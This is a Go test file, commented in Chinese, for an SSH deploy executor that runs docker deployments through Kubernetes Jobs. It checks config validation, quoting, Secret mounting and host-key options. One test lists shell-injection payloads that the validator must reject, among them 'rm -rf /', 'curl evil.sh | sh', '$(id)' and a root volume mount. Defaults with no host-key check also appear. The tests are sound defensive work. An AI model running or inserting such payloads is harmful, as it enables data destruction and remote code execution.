package executors

import (
	"context"
	"strings"
	"testing"
	"time"

	batchv1 "k8s.io/api/batch/v1"
	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/client-go/kubernetes/fake"
	clienttesting "k8s.io/client-go/testing"

	"github.com/unideploy/unideploy/internal/model"
	"github.com/unideploy/unideploy/internal/native"
	"github.com/unideploy/unideploy/internal/pipeline"

	"github.com/google/uuid"
)

const testSSHImage = "registry.example.test/tasks/alpine:test"

// validSSHConfig 合法基准配置（表驱动测试在此之上逐字段破坏）
func validSSHConfig() model.JSONMap {
	return model.JSONMap{
		"host":           "192.168.1.10",
		"port":           "2222",
		"username":       "deployer",
		"auth_type":      "password",
		"password":       "s3cret",
		"image":          "harbor.local/dist/app:v1.2.3",
		"container_name": "my-app",
		"ports":          "8080:80 443:443/udp",
	}
}

func TestParseSSHConfig(t *testing.T) {
	t.Run("合法配置全量通过", func(t *testing.T) {
		c, err := parseSSHConfig(validSSHConfig(), nil)
		if err != nil {
			t.Fatalf("合法配置不应报错: %v", err)
		}
		if c.port != 2222 {
			t.Errorf("port = %d, want 2222", c.port)
		}
		if len(c.ports) != 2 || c.ports[0] != "8080:80" || c.ports[1] != "443:443/udp" {
			t.Errorf("ports = %v, want [8080:80 443:443/udp]", c.ports)
		}
	})

	t.Run("缺省端口回落 22", func(t *testing.T) {
		cfg := validSSHConfig()
		delete(cfg, "port")
		c, err := parseSSHConfig(cfg, nil)
		if err != nil || c.port != defaultSSHPort {
			t.Errorf("缺省 port 应为 22, got (%d, %v)", c.port, err)
		}
	})

	t.Run("image 支持上游变量展开", func(t *testing.T) {
		cfg := validSSHConfig()
		cfg["image"] = "${IMAGE_REF}"
		c, err := parseSSHConfig(cfg, map[string]string{"IMAGE_REF": "harbor.local/dist/app:v9"})
		if err != nil || c.image != "harbor.local/dist/app:v9" {
			t.Errorf("image 展开失败: %q, %v", c.image, err)
		}
	})

	t.Run("必填字段缺失报错并指名字段", func(t *testing.T) {
		for _, key := range []string{"host", "username", "auth_type", "image", "container_name"} {
			cfg := validSSHConfig()
			delete(cfg, key)
			if _, err := parseSSHConfig(cfg, nil); err == nil || !strings.Contains(err.Error(), key) {
				t.Errorf("缺失 %s 应报错并指名字段, got %v", key, err)
			}
		}
	})

	t.Run("auth_type 与凭证字段配对", func(t *testing.T) {
		cfg := validSSHConfig()
		cfg["auth_type"] = "token"
		if _, err := parseSSHConfig(cfg, nil); err == nil {
			t.Error("未知 auth_type 应报错")
		}
		cfg = validSSHConfig()
		cfg["auth_type"] = "private_key"
		delete(cfg, "password")
		if _, err := parseSSHConfig(cfg, nil); err == nil || !strings.Contains(err.Error(), "private_key") {
			t.Errorf("private_key 模式缺凭证应报错, got %v", err)
		}
	})

	t.Run("注入载荷被白名单拒绝", func(t *testing.T) {
		cases := []struct{ field, value string }{
			{"host", "1.2.3.4; rm -rf /"},
			{"host", "a b.c"},
			{"username", "root reboot"},
			{"username", "ro'ot"},
			{"image", "app:v1 && curl evil.sh | sh"},
			{"image", "app:v1;rm -rf /"},
			{"image", "app:v1$(id)"},
			{"image", "app:v1`id`"},
			{"container_name", "app' -v /:/host"},
			{"container_name", "app;reboot"},
			{"ports", "8080:80; reboot"},
			{"ports", "8080:80 -v /etc:/etc"},
			{"port", "22 or 1=1"},
			{"port", "0"},
			{"port", "70000"},
		}
		for _, c := range cases {
			cfg := validSSHConfig()
			cfg[c.field] = c.value
			if _, err := parseSSHConfig(cfg, nil); err == nil {
				t.Errorf("%s=%q 应被白名单拒绝", c.field, c.value)
			}
		}
	})

	t.Run("变量展开后的注入载荷同样被拒", func(t *testing.T) {
		cfg := validSSHConfig()
		cfg["image"] = "${IMAGE_REF}"
		vars := map[string]string{"IMAGE_REF": "app:v1; reboot"}
		if _, err := parseSSHConfig(cfg, vars); err == nil {
			t.Error("上游产出含 shell 元字符应被拒绝")
		}
	})
}

func TestExpandVarsSSH(t *testing.T) {
	vars := map[string]string{"IMAGE_REF": "app:v1"}
	if got, err := ExpandVars("${IMAGE_REF}", vars); err != nil || got != "app:v1" {
		t.Errorf("ExpandVars = %q, %v; want app:v1", got, err)
	}
	if _, err := ExpandVars("harbor/${NOPE}:v1", vars); err == nil {
		t.Error("未定义变量必须失败（19d：不再原样保留）")
	}
	if got, err := ExpandVars("no-vars", vars); err != nil || got != "no-vars" {
		t.Errorf("无占位符应原样返回, got %q err=%v", got, err)
	}
}

func TestShQuote(t *testing.T) {
	if got := shQuote("abc"); got != `'abc'` {
		t.Errorf("shQuote(abc) = %s, want 'abc'", got)
	}
	if got := shQuote("it's"); got != `'it'\''s'` {
		t.Errorf("单引号应转义, got %s", got)
	}
}

func TestRemoteCommand(t *testing.T) {
	cfg := &sshConfig{
		image: "harbor.local/dist/app:v1", containerName: "my-app",
		ports: []string{"8080:80", "443:443/udp"},
	}
	cmd := remoteCommand(cfg)
	for _, want := range []string{
		`docker pull 'harbor.local/dist/app:v1'`,
		`(docker stop 'my-app' || true)`,
		`(docker rm 'my-app' || true)`,
		`docker run -d --name 'my-app'`,
		`-p '8080:80'`,
		`-p '443:443/udp'`,
	} {
		if !strings.Contains(cmd, want) {
			t.Errorf("远端命令缺少 %s\n完整命令: %s", want, cmd)
		}
	}
	// pull 必须先于 run（先取镜像再替换容器）
	if strings.Index(cmd, "docker pull") > strings.Index(cmd, "docker run") {
		t.Errorf("pull 应先于 run: %s", cmd)
	}
}

func TestContainerScript(t *testing.T) {
	cfg := &sshConfig{
		host: "10.0.0.5", port: 2222, username: "deployer",
		authType: "password", password: "x",
		image: "app:v1", containerName: "app", ports: []string{"8080:80"},
	}
	pw := containerScript(cfg)
	if !strings.Contains(pw, "command -v sshpass") || !strings.Contains(pw, "apk add --no-cache$need") {
		t.Errorf("密码模式应含 sshpass 条件补装（预装镜像跳过在线安装）: %s", pw)
	}
	if !strings.Contains(pw, "sshpass -f /root/.ssh/password ssh") {
		t.Errorf("密码模式经 sshpass 读挂载文件: %s", pw)
	}
	if !strings.Contains(pw, "-p 2222 deployer@10.0.0.5") {
		t.Errorf("应包含用户名与目标机: %s", pw)
	}
	if !strings.Contains(pw, "StrictHostKeyChecking=no") || !strings.Contains(pw, "ConnectTimeout=15") {
		t.Errorf("应包含跳过指纹确认与连接超时选项: %s", pw)
	}

	cfg.authType = "private_key"
	key := containerScript(cfg)
	if strings.Contains(key, "sshpass") {
		t.Errorf("私钥模式不应安装 sshpass: %s", key)
	}
	if !strings.Contains(key, "ssh -i /root/.ssh/private_key") {
		t.Errorf("私钥模式应以 -i 指定挂载私钥: %s", key)
	}
}

// sshTaskContext 构造手工 TaskContext；outputs 收集 ReportOutput 供断言
func sshTaskContext(cfg model.JSONMap) (*pipeline.TaskContext, *map[string]string) {
	outputs := map[string]string{}
	tc := &pipeline.TaskContext{
		RunID:     uuid.New(),
		NodeRunID: uuid.New(),
		Node: &model.PipelineNode{
			PipelineID: "11111111-1111-1111-1111-111111111111",
			NodeName:   "ssh-deploy-1",
			NodeType:   model.NodeTypeSSHDeploy,
			Config:     cfg,
		},
		Variables:      map[string]string{},
		WriteLog:       func(string) {},
		SetExternalRef: func(string) {},
		ReportOutput:   func(key, value string) { outputs[key] = value },
	}
	return tc, &outputs
}

// completeJob 终态成功的 Job（CreateJob 幂等命中后 watch 直接读到 SUCCESS）
func completeJob(name, namespace string) *batchv1.Job {
	return &batchv1.Job{
		ObjectMeta: metav1.ObjectMeta{Name: name, Namespace: namespace},
		Status: batchv1.JobStatus{
			Conditions: []batchv1.JobCondition{{Type: batchv1.JobComplete, Status: corev1.ConditionTrue}},
		},
	}
}

func TestSSHDeployExecutorSuccess(t *testing.T) {
	cs := fake.NewSimpleClientset()
	// fake 无 Job controller 推进状态：Create 时改写为 Complete 终态，watch 首轮即成功
	cs.Fake.PrependReactor("create", "jobs", func(action clienttesting.Action) (bool, runtime.Object, error) {
		obj := action.(clienttesting.CreateAction).GetObject().(*batchv1.Job)
		obj.Status.Conditions = []batchv1.JobCondition{{Type: batchv1.JobComplete, Status: corev1.ConditionTrue}}
		return false, obj, nil // 继续默认存储
	})
	e := NewSSHDeployExecutor(native.NewClientWithClientset("unideploy-test", cs), testSSHImage)
	tc, outputs := sshTaskContext(validSSHConfig())

	// ctx 5s：watch 约 2s 命中成功；日志 goroutine 无 Pod 可跟，等 ctx 到点后排空返回
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	if err := e.Execute(ctx, tc); err != nil {
		t.Fatalf("Execute 失败: %v", err)
	}
	if got := (*outputs)["DEPLOY_STATUS"]; got != "success" {
		t.Errorf("DEPLOY_STATUS = %q, want success", got)
	}
	if tc.Node.Config["host"] == "" {
		t.Fatal("config 不应被修改")
	}
	// 终态后 SSH 凭证 Secret 应被回收
	secrets, err := cs.CoreV1().Secrets("unideploy-test").List(ctx, metav1.ListOptions{})
	if err != nil {
		t.Fatalf("列 Secret 失败: %v", err)
	}
	if len(secrets.Items) != 0 {
		t.Errorf("凭证 Secret 应已回收, 仍剩 %d 个", len(secrets.Items))
	}
}

func TestSSHDeployExecutorPasswordSecretContent(t *testing.T) {
	tc, _ := sshTaskContext(validSSHConfig())

	// Execute 终态即删 Secret，此处改为手动走创建/渲染断言内容与挂载
	cfg, err := parseSSHConfig(tc.Node.Config, nil)
	if err != nil {
		t.Fatalf("解析配置失败: %v", err)
	}
	secret := sshSecretSpec("ssh-secret", "p1", "run-1", cfg)
	if string(secret.Data["password"]) != "s3cret" {
		t.Errorf("Secret 应承载密码, got %q", secret.Data["password"])
	}
	if secret.Labels[native.LabelRunID] != "run-1" {
		t.Errorf("Secret 应打 run 标签, got %v", secret.Labels)
	}
	job := sshJobSpec(sshJobInput{
		name: "ssh-x", namespace: "ns", pipelineID: "p1", runID: "run-1",
		secretName: "ssh-secret", image: testSSHImage, cfg: cfg,
	})
	vol := job.Spec.Template.Spec.Volumes[0]
	if vol.Secret == nil || vol.Secret.SecretName != "ssh-secret" || vol.Secret.DefaultMode == nil || *vol.Secret.DefaultMode != 0o400 {
		t.Errorf("凭证卷应只读挂载且 0400, got %+v", vol)
	}
	mount := job.Spec.Template.Spec.Containers[0].VolumeMounts[0]
	if mount.MountPath != "/root/.ssh" || !mount.ReadOnly {
		t.Errorf("挂载点应为 /root/.ssh 只读, got %+v", mount)
	}
	if job.Spec.Template.Spec.Containers[0].Image != testSSHImage {
		t.Errorf("基础镜像应为定版 %s, got %s", testSSHImage, job.Spec.Template.Spec.Containers[0].Image)
	}
	if job.Spec.ActiveDeadlineSeconds == nil || *job.Spec.ActiveDeadlineSeconds != sshJobDeadline {
		t.Errorf("Job 应带超时兜底, got %v", job.Spec.ActiveDeadlineSeconds)
	}
	if job.Spec.Template.Spec.AutomountServiceAccountToken == nil || *job.Spec.Template.Spec.AutomountServiceAccountToken {
		t.Error("ssh_deploy Pod 应关闭 automountServiceAccountToken（与 native/job.go 同规则）")
	}
}

func TestSSHDeployExecutorPrivateKeyContent(t *testing.T) {
	cfg := validSSHConfig()
	cfg["auth_type"] = "private_key"
	cfg["private_key"] = "-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----"
	delete(cfg, "password")
	c, err := parseSSHConfig(cfg, nil)
	if err != nil {
		t.Fatalf("私钥配置解析失败: %v", err)
	}
	secret := sshSecretSpec("ssh-secret", "p1", "run-1", c)
	if string(secret.Data["private_key"]) == "" {
		t.Error("Secret 应承载私钥")
	}
	if _, ok := secret.Data["password"]; ok {
		t.Error("私钥模式不应写入密码键")
	}
}

// TestSSHDeployKnownHostsConfig known_hosts 可选项：非空启用严格指纹校验并
// 随 Secret 挂载；为空保持默认（跳过确认）且不写 known_hosts 键
func TestSSHDeployKnownHostsConfig(t *testing.T) {
	cfg := validSSHConfig()
	cfg["known_hosts"] = "10.0.0.5 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAItest"
	c, err := parseSSHConfig(cfg, nil)
	if err != nil {
		t.Fatalf("含 known_hosts 配置解析失败: %v", err)
	}
	script := containerScript(c)
	if !strings.Contains(script, "UserKnownHostsFile=/root/.ssh/known_hosts") {
		t.Errorf("known_hosts 模式应指向挂载路径: %s", script)
	}
	if strings.Contains(script, "StrictHostKeyChecking=no") || strings.Contains(script, "UserKnownHostsFile=/dev/null") {
		t.Errorf("known_hosts 模式不应再跳过指纹确认: %s", script)
	}
	if !strings.Contains(script, "StrictHostKeyChecking=yes") {
		t.Errorf("known_hosts 模式应严格校验指纹: %s", script)
	}
	secret := sshSecretSpec("ssh-secret", "p1", "run-1", c)
	if string(secret.Data["known_hosts"]) != cfg["known_hosts"] {
		t.Errorf("Secret 应原样承载 known_hosts, got %q", secret.Data["known_hosts"])
	}

	// 缺省：保持旧行为
	c2, err := parseSSHConfig(validSSHConfig(), nil)
	if err != nil {
		t.Fatalf("缺省配置解析失败: %v", err)
	}
	script2 := containerScript(c2)
	if !strings.Contains(script2, "StrictHostKeyChecking=no") {
		t.Errorf("缺省应保持跳过指纹确认: %s", script2)
	}
	secret2 := sshSecretSpec("ssh-secret", "p1", "run-1", c2)
	if _, ok := secret2.Data["known_hosts"]; ok {
		t.Error("缺省不应写入 known_hosts 键")
	}
}

func TestSSHDeployExecutorFailure(t *testing.T) {
	// executor 的 Job 名由 DeriveJobName(time.Now) 动态生成，全链路预置难命中；
	// watch 单元层覆盖 FAILURE 分支。预置带 job-name 标签的 Pod 让日志 goroutine
	// 立即找到并快速退出（fake 不支持日志流，FollowContainerLog 直接报错返回）
	cs := fake.NewSimpleClientset(
		&batchv1.Job{
			ObjectMeta: metav1.ObjectMeta{Name: "ssh-failed", Namespace: "unideploy-test"},
			Status: batchv1.JobStatus{
				Conditions: []batchv1.JobCondition{{Type: batchv1.JobFailed, Status: corev1.ConditionTrue}},
			},
		},
		&corev1.Pod{
			ObjectMeta: metav1.ObjectMeta{
				Name:      "ssh-failed-pod",
				Namespace: "unideploy-test",
				Labels:    map[string]string{"job-name": "ssh-failed"},
			},
		},
	)
	e := NewSSHDeployExecutor(native.NewClientWithClientset("unideploy-test", cs), testSSHImage)
	tc, _ := sshTaskContext(validSSHConfig())

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	err := e.watch(ctx, "ssh-failed", tc)
	if err == nil || !strings.Contains(err.Error(), "SSH 部署失败") {
		t.Errorf("FAILURE 终态应报错, got %v", err)
	}
}

func TestSSHDeployExecutorInvalidConfigNoClusterCall(t *testing.T) {
	// 空 clientset（无任何预置对象）：配置非法应在触达集群前失败
	cs := fake.NewSimpleClientset()
	e := NewSSHDeployExecutor(native.NewClientWithClientset("unideploy-test", cs), testSSHImage)
	cfg := validSSHConfig()
	cfg["image"] = "app:v1; reboot"
	tc, _ := sshTaskContext(cfg)

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	if err := e.Execute(ctx, tc); err == nil {
		t.Fatal("注入载荷应执行前拒绝")
	}
	jobs, _ := cs.BatchV1().Jobs("unideploy-test").List(ctx, metav1.ListOptions{})
	if len(jobs.Items) != 0 {
		t.Errorf("拒绝路径不应创建 Job, 实际 %d 个", len(jobs.Items))
	}
}
